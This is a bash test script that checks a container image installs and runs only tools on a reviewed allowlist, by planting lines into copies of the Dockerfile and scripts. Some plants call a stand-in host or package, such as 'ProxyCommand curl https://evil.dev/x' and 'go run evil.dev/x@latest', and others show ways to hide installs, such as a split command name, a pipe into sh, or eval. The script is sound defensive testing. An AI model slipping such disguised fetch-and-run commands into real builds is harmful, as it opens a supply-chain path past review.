#!/usr/bin/env bash
# tests/test-base-image-tool-allowlist.sh -- the base image installs, and the
# floor's scripts run, only tools on the reviewed list tests/base-image-tool-allowlist
# (rip-cage-0xm8.3, ADR-005 D12).
#
# tests/test-floor-names-no-agent.sh catches five known agent and multiplexer
# names; this one catches a tool nobody thought of. tests/base-image-tool-names.py
# reads the names out of cage/Dockerfile, the shell scripts in cage/init,
# cage/floor and cage/boot, the other files the Dockerfile copies in, and
# cage/agent/settings.json. Its docstring lists what it does not see.
#
#   F1 every name found is on the list, in a tier that allows it there.
#   F2 every list line is well formed: tier, names, reason; no name twice.
#   F3 every listed name is still found.
#   S* self-checks: a tool planted in a copy of the tree is reported by name.
#   U* self-checks: a planted line the reader cannot read is an error.
#   Q* self-checks: a planted ordinary line that installs nothing new is quiet.
#
# Host-only: python3 and awk; no docker, no msb.
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "${SCRIPT_DIR}/.." && pwd)"
ALLOW="${SCRIPT_DIR}/base-image-tool-allowlist"
FAILURES=0
TOTAL=0
pass() { TOTAL=$((TOTAL + 1)); echo "PASS  [$TOTAL] $1"; }
fail() { TOTAL=$((TOTAL + 1)); FAILURES=$((FAILURES + 1)); echo "FAIL  [$TOTAL] $1 -- ${2:-}"; }

echo "=== test-base-image-tool-allowlist.sh ==="

T=$(mktemp -d /tmp/rc-tool-allow-XXXXXX) || { echo "FAIL: cannot create a temp dir"; exit 1; }
trap 'rm -rf "$T"' EXIT

_names() { python3 "${SCRIPT_DIR}/base-image-tool-names.py" "$1"; }

# _unlisted NAMES -> one "<name> (<where>)" per found name the list does not allow
# there. A floor tool may be used anywhere, default and run tools only as such; the
# default stage's boot hooks may run any of the three.
_unlisted() {
  awk -F'\t' '
    FILENAME == ARGV[1] { ok[$1 "\t" $2] = 1; next }
    $1 == "hook" && (("default\t" $2) in ok || ("run\t" $2) in ok) { next }
    !(("floor\t" $2) in ok) && !(($1 "\t" $2) in ok) {
      what = $1 ~ /^(run|hook)$/ ? "run by" : "installed at"
      print "    " $2 " -- " what " " $3
    }' "$T/entries" "$1" | sort -u
}

# The list as "<tier><TAB><name>" lines; malformed lines go to $T/bad.
: > "$T/bad"
awk -v bad="$T/bad" '
  /^[[:space:]]*(#|$)/ { next }
  {
    at = index($0, " :: ")
    n = split(substr($0, 1, at ? at - 1 : 0), w, /[[:space:]]+/)
    if (!at || n < 2 || w[1] !~ /^(floor|default|hook|run)$/ || substr($0, at + 4) !~ /[^[:space:]]/) {
      print "    line " NR ": " $0 > bad; next
    }
    for (i = 2; i <= n; i++) {
      if (seen[w[i]]++) print "    line " NR ": " w[i] " is listed twice" > bad
      print w[1] "\t" w[i]
    }
  }' "$ALLOW" > "$T/entries"

if ! _names "$REPO_ROOT" > "$T/names" || ! grep -q '^floor' "$T/names" \
   || ! grep -q '^default' "$T/names" || ! grep -q '^run' "$T/names"; then
  fail "the tool names can be read" "see the error above; a kind with no names means the reader is broken"
  echo "--- Results: ${FAILURES} failure(s) ---"; exit 1
fi

# F1
_out=$(_unlisted "$T/names")
if [[ -z "$_out" ]]; then
  pass "F1 every tool the base image installs or runs is on the reviewed list ($(cut -f2 "$T/names" | sort -u | wc -l | tr -d ' ') names)"
else
  fail "F1 tools not on the reviewed list" "put each in a recipe under examples/, or review it into tests/base-image-tool-allowlist:"$'\n'"$_out"
fi

# F2
if [[ ! -s "$T/bad" ]]; then
  pass "F2 every list line has a tier, names and a reason, and no name twice"
else
  fail "F2 malformed lines in tests/base-image-tool-allowlist" $'\n'"$(cat "$T/bad")"
fi

# F3: found under its own tier; a default tool also counts when only a hook runs it.
_stale=$(awk -F'\t' '
  FILENAME == ARGV[1] { hit[$1 "\t" $2] = 1; if ($1 == "hook") hit["default\t" $2] = 1; next }
  !($0 in hit) { print "    " $1 " " $2 }' "$T/names" "$T/entries")
if [[ -z "$_stale" ]]; then
  pass "F3 every listed tool is still used where the list says"
else
  fail "F3 stale names in tests/base-image-tool-allowlist (delete them)" $'\n'"$_stale"
fi

# _tree -- a fresh copy of what the reader reads, in $T/tree, with two scripts
# under planted/ for a planted COPY to name.
_tree() {
  rm -rf "$T/tree"
  mkdir -p "$T/tree/planted"
  cp -R "${REPO_ROOT}/cage" "${REPO_ROOT}/examples" "$T/tree/"
  ln -s "${REPO_ROOT}/tests" "$T/tree/tests"
  cat > "$T/tree/planted/setup.sh" <<'EOF'
#!/bin/sh
# apt-get install -y in-a-comment
apt-get update && apt-get install -y \
    jq-extra
EOF
  # shellcheck disable=SC2016  # planted text, not for this shell to expand
  echo 'apt-get install -y "$1"' > "$T/tree/planted/install-arg"
  printf '#!/bin/sh\ndolt version\n' > "$T/tree/planted/50-x"
  printf '#!/bin/sh\nnp\\\nx -y cowsay\n' > "$T/tree/planted/split.sh"
  printf '#!/bin/sh\nsu agent -c "\n  apt-get install -y git"\nsu agent -c "\n  apt-get install -y git" || die "not installed"\n' \
    > "$T/tree/planted/multi.sh"
}

# _plant LABEL WANT FILE AWK -- rewrite FILE in a copy of the tree with the awk
# program AWK; the check must then report WANT.
_plant() {
  local label="$1" want="$2" file="$3" prog="$4" got
  _tree
  awk "$prog" "${REPO_ROOT}/${file}" > "$T/tree/${file}"
  if cmp -s "${REPO_ROOT}/${file}" "$T/tree/${file}"; then
    fail "$label" "the plant changed nothing in ${file}"; return
  fi
  if ! _names "$T/tree" > "$T/planted"; then
    fail "$label" "the planted tree could not be read"; return
  fi
  got=$(_unlisted "$T/planted")
  if grep -qF "    ${want} -- " <<<"$got"; then
    pass "$label"
  else
    fail "$label" "wanted '${want}' reported, got: ${got:-nothing}"
  fi
}

# _unread LABEL WANT TEXT -- with TEXT at the end of the Dockerfile the reader
# must stop with an error that holds WANT.
_unread() {
  local label="$1" want="$2" got
  _tree
  printf '%s\n' "$3" >> "$T/tree/cage/Dockerfile"
  if got=$(_names "$T/tree" 2>&1 >/dev/null); then
    fail "$label" "read without an error"
  elif grep -qF -e "$want" <<<"$got"; then
    pass "$label"
  else
    fail "$label" "wanted '${want}' in the error, got: ${got}"
  fi
}

# _quiet LABEL TEXT -- with TEXT at the end of the Dockerfile the reader reads on
# and reports nothing off the list.
_quiet() {
  local label="$1" got
  _tree
  printf '%s\n' "$2" >> "$T/tree/cage/Dockerfile"
  if ! got=$(_names "$T/tree" 2>&1 >"$T/planted"); then
    fail "$label" "the reader stopped: ${got}"; return
  fi
  got=$(_unlisted "$T/planted")
  if [[ -z "$got" ]]; then pass "$label"; else fail "$label" "reported: ${got}"; fi
}

DF=cage/Dockerfile
_plant "S1 an apt package added at the end of the Dockerfile is caught" jq-extra "$DF" \
  '{ print } END { print "RUN apt-get install -y jq-extra" }'
_plant "S2 an apt package added to the floor's own install list is caught" ripgrep "$DF" \
  '{ print } /^    curl git openssh-client/ { print "    ripgrep \\" }'
_plant "S3 a default-image tool installed in the floor stage is caught" wget "$DF" \
  '/^FROM floor-base AS floor$/ { print "RUN apt-get update && apt-get install -y wget" } { print }'
_plant "S4 a release download in the floor stage is caught" github.com/gastownhall/beads "$DF" \
  '/^FROM floor-base AS floor$/ { print "RUN curl -fsSL https://github.com/gastownhall/beads/releases/download/v1/bd.tgz | tar xz" } { print }'
_plant "S5 a global npm package is caught" @openai/codex "$DF" \
  '{ print } END { print "RUN npm install -g @openai/codex@1.2.3" }'
_plant "S6 a binary copied from another image is caught" ghcr.io/x/tool "$DF" \
  '{ print } END { print "COPY --from=ghcr.io/x/tool /tool /usr/local/bin/tool" }'
# shellcheck disable=SC2016  # planted text, not for this shell to expand
_plant "S7 a command init runs inside \$(...) is caught" dolt cage/init/init-rip-cage.sh \
  '{ print } END { print "if true; then x=\"$(dolt version 2>/dev/null)\"; fi" }'
_plant "S8 a tool init only looks for is caught" mise cage/init/init-rip-cage.sh \
  '{ print } END { print "command -v mise >/dev/null 2>&1 && echo found" }'
_plant "S9 a tool the floor probe names by path is caught" bun cage/floor/floor-probe.sh \
  '{ print } END { print "[ -x /usr/local/bin/bun ]" }'
_plant "S10 a server command in the settings template is caught" bunx cage/agent/settings.json \
  '{ sub(/"command": "python3"/, "\"command\": \"bunx\"") } { print }'

_plant "S11 a package npx downloads and runs is caught" cowsay "$DF" \
  '{ print } END { print "RUN npx -y cowsay@1.6.0 hi" }'
_plant "S12 a package named by a runner's flag is caught" left-pad "$DF" \
  '{ print } END { print "RUN npm exec --package=left-pad -- node -v" }'
_plant "S13 a package a copied script installs is caught" jq-extra "$DF" \
  '{ print } END { print "COPY planted/setup.sh /tmp/\nRUN sh /tmp/setup.sh" }'
_plant "S14 the same script inside a copied folder is caught" jq-extra "$DF" \
  '{ print } END { print "COPY [\"planted/setup.sh\", \"cage/guards\", \"/opt/\"]" }'
_plant "S15 a tool claude's boot hook runs is caught" dolt examples/claude/init.d/10-claude \
  '{ print } END { print "dolt version" }'
_plant "S16 a tool pi's boot hook runs is caught" dolt examples/pi/init.d/20-pi \
  '{ print } END { print "dolt version" }'
_plant "S17 a download in a copied guard file is caught" evil.dev/x cage/guards/ssh/ssh_config \
  '{ print } END { print "ProxyCommand curl https://evil.dev/x" }'
_plant "S18 a script copied into init.d from any folder is read as a hook" dolt "$DF" \
  '{ print } END { print "COPY planted/50-x /etc/rip-cage/init.d/50-x" }'
_plant "S19 a tab after RUN is read" jq-extra "$DF" \
  '{ print } END { print "RUN\tapt-get install -y jq-extra" }'
_plant "S20 a tab after COPY is read" jq-extra "$DF" \
  '{ print } END { print "COPY\tplanted/setup.sh /x" }'
# shellcheck disable=SC2016  # planted text, not for this shell to expand
_plant "S21 a runner inside an echo string is caught" cowsay "$DF" \
  '{ print } END { print "RUN echo \"$(npx -y cowsay)\"" }'
# shellcheck disable=SC2016  # planted text, not for this shell to expand
_plant "S22 a runner inside a for list is caught" cowsay "$DF" \
  '{ print } END { print "RUN for f in $(npx -y cowsay); do true; done" }'
_plant "S23 go run of a remote package is caught" evil.dev/x "$DF" \
  '{ print } END { print "RUN go run evil.dev/x@latest" }'
_plant "S24 cargo binstall is caught" evil-crate "$DF" \
  '{ print } END { print "RUN cargo binstall evil-crate" }'
_plant "S25 dpkg --install is caught" /tmp/x.deb "$DF" \
  '{ print } END { print "RUN dpkg --install /tmp/x.deb" }'
_plant "S26 uv add is caught" evil-py "$DF" \
  '{ print } END { print "RUN uv add evil-py" }'
_plant "S27 a name on the hook tier may not be installed" pi "$DF" \
  '{ print } END { print "RUN npm install -g pi" }'
_plant "S28 the package beside a runner's --with is caught" evil-py "$DF" \
  '{ print } END { print "RUN uvx --with git evil-py" }'
_plant "S29 a package flag after the runner's operand is caught" left-pad "$DF" \
  '{ print } END { print "RUN npm exec git --package left-pad" }'
_plant "S30 a runner in a RUN written as a JSON list is caught" cowsay "$DF" \
  '{ print } END { print "RUN [\"npx\", \"-y\",\"cowsay\"]" }'
_plant "S31 a runner in the shell text of one is caught" cowsay "$DF" \
  '{ print } END { print "RUN [ \"sh\", \"-c\", \"echo hi && npx cowsay\" ]" }'
_plant "S32 a second runner after a newline in one is caught" evil-py "$DF" \
  '{ print } END { print "RUN [\"sh\", \"-c\", \"npx -y git\\nuvx evil-py\"]" }'
_plant "S33 an install in one is caught" evil "$DF" \
  '{ print } END { print "RUN --network=default [\"npm\", \"install\", \"-g\", \"evil\"]" }'
_plant "S34 a runner whose name is quoted is caught" cowsay "$DF" \
  '{ print } END { print "RUN \"npx\" cowsay" }'
_plant "S35 a runner name with a version is caught" cowsay "$DF" \
  '{ print } END { print "RUN npx@latest cowsay" }'
_plant "S36 an install by a package manager npx fetched at a version is caught" evil "$DF" \
  '{ print } END { print "RUN npx npm@latest install -g evil" }'
_plant "S37 a runner after an echo of the words for x in is caught" cowsay "$DF" \
  '{ print } END { print "RUN echo for x in && npx -y cowsay" }'
_plant "S38 a package after the words for x in is caught" evil "$DF" \
  '{ print } END { print "RUN npm install -g git for x in evil" }'
# \047 is a single quote.
_plant "S39 a runner after an echo inside single quotes is caught" cowsay "$DF" \
  '{ print } END { print "RUN echo \047echo \"\047; npx -y cowsay; echo \047\"\047" }'
_plant "S40 a runner name split by a backslash and a newline is caught" cowsay "$DF" \
  '{ print } END { print "RUN np\\\nx -y cowsay" }'
_plant "S41 the same in a copied script is caught" cowsay "$DF" \
  '{ print } END { print "COPY planted/split.sh /x" }'
_plant "S42 a runner after a for list, in the same line, is caught" cowsay "$DF" \
  '{ print } END { print "RUN for x in a b & npx -y cowsay" }'
_plant "S43 a runner after a message that ends in an escaped quote is caught" cowsay "$DF" \
  '{ print } END { print "RUN echo \"a 5\\\"\"; npx -y cowsay; echo \"all done\"" }'
_plant "S44 a message piped into a shell is read" cowsay "$DF" \
  '{ print } END { print "RUN echo \"a \\\"b\\\"; npx -y cowsay\" | sh" }'
_plant "S45 the same through sudo and a path" cowsay "$DF" \
  '{ print } END { print "RUN echo \"npx -y cowsay\" | sudo -u agent /bin/bash" }'
_plant "S46 a redirect before the pipe into a shell" cowsay "$DF" \
  '{ print } END { print "RUN echo \"npx -y cowsay\" 2>&1 | sh" }'
_plant "S47 a message piped with |& is read" cowsay "$DF" \
  '{ print } END { print "RUN echo \"npx -y cowsay\" |& sh" }'
_plant "S48 a second echo argument before the pipe" cowsay "$DF" \
  '{ print } END { print "RUN echo \"npx -y cowsay\" \"done\" | sh" }'
_plant "S49 a message piped into su is read" cowsay "$DF" \
  '{ print } END { print "RUN echo \"npx -y cowsay\" | su" }'
_plant "S50 a message piped through tee into a shell" cowsay "$DF" \
  '{ print } END { print "RUN echo \"npx -y cowsay\" | tee log | sh" }'

# shellcheck disable=SC2016  # planted text, not for this shell to expand
{
_unread "U1 a heredoc RUN stops the reader" "cannot read a heredoc" $'RUN <<EOF\napt-get install -y jq-extra\nEOF'
_unread "U2 a heredoc with a dash and a quoted tag stops it" "cannot read a heredoc" $'RUN bash <<-\'EOF\'\napt-get install -y jq-extra\nEOF'
_unread "U3 a script a COPY heredoc writes stops it" "cannot read a heredoc" $'COPY <<EOF /x.sh\napt-get install -y jq-extra\nEOF'
_unread "U4 a package named by an ARG stops it" "which package" $'ARG PKG=jq-extra\nRUN apt-get install -y ${PKG}'
_unread "U5 a quoted variable beside a listed package stops it" "which package" 'RUN apt-get install -y jq "$PKG"'
_unread "U6 packages from \$(...) stop it" "which package" 'RUN apt-get install -y $(cat /tmp/list)'
_unread "U7 packages fed by xargs stop it" "which packages" 'RUN echo jq-extra | xargs apt-get install -y'
_unread "U8 xargs beside a listed package stops it" "which packages" 'RUN echo jq-extra | xargs -r apt-get install -y jq'
_unread "U9 an install that names no package stops it" "which packages" 'RUN npm install --omit=dev'
_unread "U10 a runner whose package is a variable stops it" "which package" 'RUN npx -y $PKG'
_unread "U11 a copied script that installs its argument stops it" "planted/install-arg:1" $'COPY planted/install-arg /x\nRUN sh /x jq-extra'
_unread "U12 a COPY source named by a variable stops it" "COPY source" $'ARG S=planted/setup.sh\nCOPY $S /x'
_unread "U13 a runner fed by xargs stops it" "which packages" 'RUN echo cowsay | xargs npx -y git'
_unread "U14 a runner given no package stops it" "which packages" 'RUN npx -y'
_unread "U15 npm ci, which reads a lock file, stops it" "which packages" 'RUN npm ci'
_unread "U16 a heredoc with a backslash tag stops it" "cannot read a heredoc" $'RUN <<\\EOF\napt-get install -y jq-extra\nEOF'
_unread "U17 the same after a command stops it" "cannot read a heredoc" $'RUN bash <<\\EOF\napt-get install -y jq-extra\nEOF'
_unread "U18 uvx --python, whose value is no package, stops it" "--python may take a value" 'RUN uvx --python python3 evil-py'
_unread "U19 npx --cache stops it" "--cache may take a value" 'RUN npx --cache git cowsay'
_unread "U20 a redirect before the runner's package stops it" "> may take a value" 'RUN npx > git cowsay'
_unread "U21 a ; inside a runner's quoted flag value stops it" "which packages" 'RUN uvx --with "git;python_version<3.9" evil-py'
_unread "U22 a ; inside an installer's quoted package stops it" "which packages" 'RUN pip install "git;python_version<3.9" evil-py'
_unread "U23 the same in a RUN written as a JSON list stops it" "which packages" 'RUN ["pip", "install", "git;python_version<3.9", "evil-py"]'
_unread "U24 npm ci in a JSON list stops it" "which packages" 'RUN ["npm", "ci"]'
_unread "U25 npm ci with a ; right after it stops it" "which packages" 'RUN npm ci; true'
_unread "U26 a runner with nothing after it in a JSON list stops it" "which packages" 'RUN ["npx"]'
_unread "U27 a ; in a quote that opens inside a runner's package stops it" "which packages" 'RUN npx git";x" cowsay'
_unread "U28 the same in an installer's package stops it" "which packages" "RUN pip install git';x' evil-py"
_unread "U29 the same inside sh -c stops it" "which packages" "RUN sh -c \"pip install git';x' evil-py\""
_unread "U30 a ; in a second echo argument before a pipe stops it" "which packages" 'RUN echo "npx -y cowsay" "a;b" | sh'
_quiet "Q1 an install on the last line of a string over several lines" $'COPY planted/multi.sh /x'
_quiet "Q2 a quoted package after a string that ends in an escaped quote" 'RUN printf "export A=\"b\"" >> /etc/profile && apt-get install -y "git=1:2.*"'
_quiet "Q3 an echo of an install, inside single quotes" "RUN su agent -c 'echo \"next: npm install -g foo\"'"
_quiet "Q4 an echo of an install, in a \$(...) in double quotes" 'RUN x="$(echo "next: npm install -g foo")"'
_quiet "Q5 an echo with a redirect and no pipe, before another command" 'RUN echo "next: npm install -g foo" >&2 && true | cat'
# Q6-Q8 pin the substitution shapes the reader's docstring names as not seen.
_quiet "Q6 not seen: an echo in a \$(...) in command position" 'RUN $(echo "npx -y cowsay")'
_quiet "Q7 not seen: the same in backticks" 'RUN `echo "npx -y cowsay"`'
_quiet "Q8 not seen: the same handed to eval" 'RUN eval "$(echo "npx -y cowsay")"'
}

echo "--- Results: ${FAILURES} failure(s) ---"
[[ $FAILURES -eq 0 ]]
